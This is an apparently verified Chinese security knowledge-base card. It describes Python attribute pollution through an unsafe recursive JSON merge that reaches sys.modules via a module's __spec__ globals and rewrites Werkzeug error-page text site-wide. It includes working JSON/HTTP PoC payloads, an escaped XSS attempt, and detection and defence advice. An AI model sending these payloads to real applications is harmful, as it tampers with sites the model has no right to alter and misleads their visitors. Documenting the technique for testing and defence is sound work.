---
id: web-python-prototype-pollution-werkzeug-errorpage-description-pollution
title: Python 原型链污染篡改 Werkzeug 错误页 description：经 __spec__ 取 sys.modules，全站错误页文案持久污染（该渲染点转义使 XSS 不成立）
type: scenario
domain: web
path: web/python
technique: python-prototype-pollution-werkzeug-exception-description
tags:
- python
- prototype-pollution
- attribute-pollution
- class-pollution
- merge
- flask
- werkzeug
- error-page
- dunder
- globals
- content-spoofing
cve: []
severity: low
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1115
  verified_at: '2026-12-13T04:09:48+08:00'
  notes: 已对照原文全文及14张图核对：setattr污染exceptions.description经500/404页回显中文、math.__spec__取sys原型链payload回显1263、XSS被autoescape转义为实体均与截图一致；500元组与Response.data负结果未建卡，边界如实；无比赛名；原文未标受影响版本区间故不设versions
url: /docs/web/python/web-python-prototype-pollution-werkzeug-errorpage-description-pollution/
draft: false
kb_aliases:
- werkzeug.exceptions.NotFound.description 污染
- 错误页文案持久污染
- __spec__ __init__ __globals__ sys 跳板
- 原型链污染改错误页
- Python 属性污染错误页 description
---

## 一句话结论

存在 Python 属性污染入口（递归 merge 用户 JSON 且不拦 dunder 键）时，即使入口模块没有导入 `sys`，也能经任意已导入模块对象的 `__spec__.__init__.__globals__['sys']` 拿到 `sys.modules`，进而把 `werkzeug.exceptions.NotFound.description`（及 500 等同类异常类的 `description`）改成任意文案；此后全站对应错误页持续显示被污染内容，直到进程重启（持久化错误页内容污染）。该渲染点经自动转义，写入 `<script>` 只会得到 HTML 实体文本，直接 XSS 不成立。

## 原理

- **错误页文案是异常类的类属性**：Werkzeug 的 `werkzeug.exceptions` 为每个 HTTP 状态码定义异常类，类上的 `description` 是预先写死的类属性；Flask 未接管错误时错误响应页直接渲染它。类属性是进程级全局，改一次对所有后续同类错误请求生效，直到重启。
- **为什么用 `__spec__` 绕到 sys**：普通的 Flask 入口模块通常只 `import flask`/业务模块，并不 `import sys`，因此 `__init__.__globals__` 里没有可直接污染的 `sys`。但任意已导入的模块对象 M 都带有 `__spec__`（`importlib.machinery.ModuleSpec` 实例），`ModuleSpec.__init__` 定义在解释器引导模块 `importlib._bootstrap` 中，该方法对象的 `__globals__` 就是引导模块的命名空间，其中必有 `sys`。于是污染路径 `__init__.__globals__.<任意模块>.__spec__.__init__.__globals__.sys.modules` 在所有 Python 3 进程内都成立。
- **为什么 merge 能沿这条路写下去**：脆弱 merge 对每个 key 先 `hasattr(dst, key)`，为真且 value 为 dict 就 `getattr` 递归，最终对非 dict 值 `setattr`；Python 对象天然有 `__init__`、`__globals__`、`__spec__` 等属性，`sys.modules` 是 dict，merge 实现对 dict 键赋值与对象属性写入混合递归即可一路写到 `NotFound.description`。
- **子模块可达性**：`werkzeug.exceptions` 被 Flask 导入后是 `werkzeug` 包的属性，`sys.modules['werkzeug'].exceptions.NotFound` 即异常类。
- **XSS 为何不成立**：默认错误页由 Jinja2 模板渲染，`description` 经过 autoescape，`<script>alert(1)</script>` 在响应体中变为 `&lt;script&gt;alert(1)&lt;/script&gt;`（原文实测），只显示文本、不执行脚本。该落点只能做文案污染/内容欺骗。

## 触发条件

- 存在把用户可控嵌套 JSON 递归合并进对象的入口（`hasattr`/`getattr`/`setattr` 或 `__dict__` 递归），未过滤 `__` 开头/结尾的 key；或存在其它可写任意属性路径的原型链污染原语。
- merge 实现同时支持字典键写入与对象属性递归（payload 路径沿途经过 `sys.modules` 等 dict）。
- 应用使用 Flask/Werkzeug 默认错误页（未被 nginx 或自定义静态错误页完全替换），目标异常类在进程内已加载（Flask 应用必然加载 werkzeug）。
- 能触发对应状态码：404 访问任意不存在路径即可；500 需应用自身出现未捕获异常。

## 利用步骤

1. 确认污染入口能递归写入嵌套 dict：提交含 dunder key 的 JSON，观察是否报错或可探测状态变化。
2. 若入口模块全局直接有 `sys`，可直接 `{"__init__":{"__globals__":{"sys":{"modules":{...}}}}}`；否则选一个已导入模块（如 `math`）用 `__spec__` 桥。
3. 发污染包把 `werkzeug.exceptions.NotFound.description` 改成标记字符串。
4. 访问任意不存在路径，404 页面正文出现标记即污染成功；全站所有 404 均为该文案，直到进程重启。
5. 需要 500 页同理污染 `InternalServerError.description`；再触发未捕获异常查看页面。
6. 测试 XSS 边界：写入 `<script>alert(1)</script>`，响应体被实体编码，确认该落点无法执行脚本。

## PoC

入口模块未导入 sys 时，经 `math` 的 `__spec__` 取 sys：

```http
POST /asd HTTP/1.1
Host: target:5002
Content-Type: application/json

{
  "__init__": {
    "__globals__": {
      "math": {
        "__spec__": {
          "__init__": {
            "__globals__": {
              "sys": {
                "modules": {
                  "werkzeug": {
                    "exceptions": {
                      "NotFound": {
                        "description": "polluted-by-attacker"
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}
```

随后 `GET /any-not-exist-path`，404 页面正文显示 `polluted-by-attacker`。

入口模块已导入 sys 时的直连变体：

```json
{"__init__":{"__globals__":{"sys":{"modules":{"werkzeug":{"exceptions":{"NotFound":{"description":"polluted-by-attacker"}}}}}}}}
```

XSS 尝试（结果被转义）：

```json
{"__init__":{"__globals__":{"math":{"__spec__":{"__init__":{"__globals__":{"sys":{"modules":{"werkzeug":{"exceptions":{"NotFound":{"description":"<script>alert(1)</script>"}}}}}}}}}}}}
```

404 响应中显示为 `&lt;script&gt;alert(1)&lt;/script&gt;`，不执行。

## 变体与关联

- 跳板变体：`math` 可换成任意已在 `__init__.__globals__` 中的模块；`__class__.<method>.__globals__`、`__class__.__init__.__globals__` 为等价入口；sys 直接可达时无需绕 `__spec__`。
- 落点变体：`NotFound`（404）、`InternalServerError`（500）、`MethodNotAllowed`（405）等所有 Werkzeug 异常类的 `description` 都是类属性，改一次全站对应状态码页面持续生效。
- 关联：[[web-python-ssti-werkzeug-server-class-attribute-status-header-errorpage-echo]]（同一 description 落点，但入口为无回显 SSTI，可直接执行 setattr 与命令回显；本卡入口是无 SSTI 的原型链污染，无命令执行能力，用于持久页面内容污染，触发条件与 PoC 不同）。
- 关联：[[web-python-recursive-merge-class-pollution-globals-rce]]（同一 merge→`__globals__` 总卡，sink 为提权/secret_key/白名单 RCE；本卡补充 `__spec__` 取 sys 的跳板与错误页文案落点）。
- 关联：[[web-python-attribute-pollution-ospath-pardir-jinja-traversal-bypass]]（同入口，落点为模板目录穿越文件读取）。
- 边界：仅文案污染，严重性低；XSS 在该渲染点被 autoescape 阻断，原文未打通；污染只在当前进程，多 worker 需逐个命中；重启即恢复。

## 检测与防御

- 检测：JSON 请求体出现 `__spec__`、`__globals__`、`sys`、`modules`、`werkzeug`、`exceptions` 等组合 key（注意 `_` 转义变形）；404/500 页面文案突变、出现攻击者标记或脚本文本；进程重启后恢复原状。
- 防御：merge 改用字段白名单/显式赋值，拒绝所有 dunder key 与未知字段；错误页使用不含运行期可变类属性的自定义静态页面；WAF 拦截 dunder key 组合（需先还原 JSON 转义）；确认被污染后重启进程。
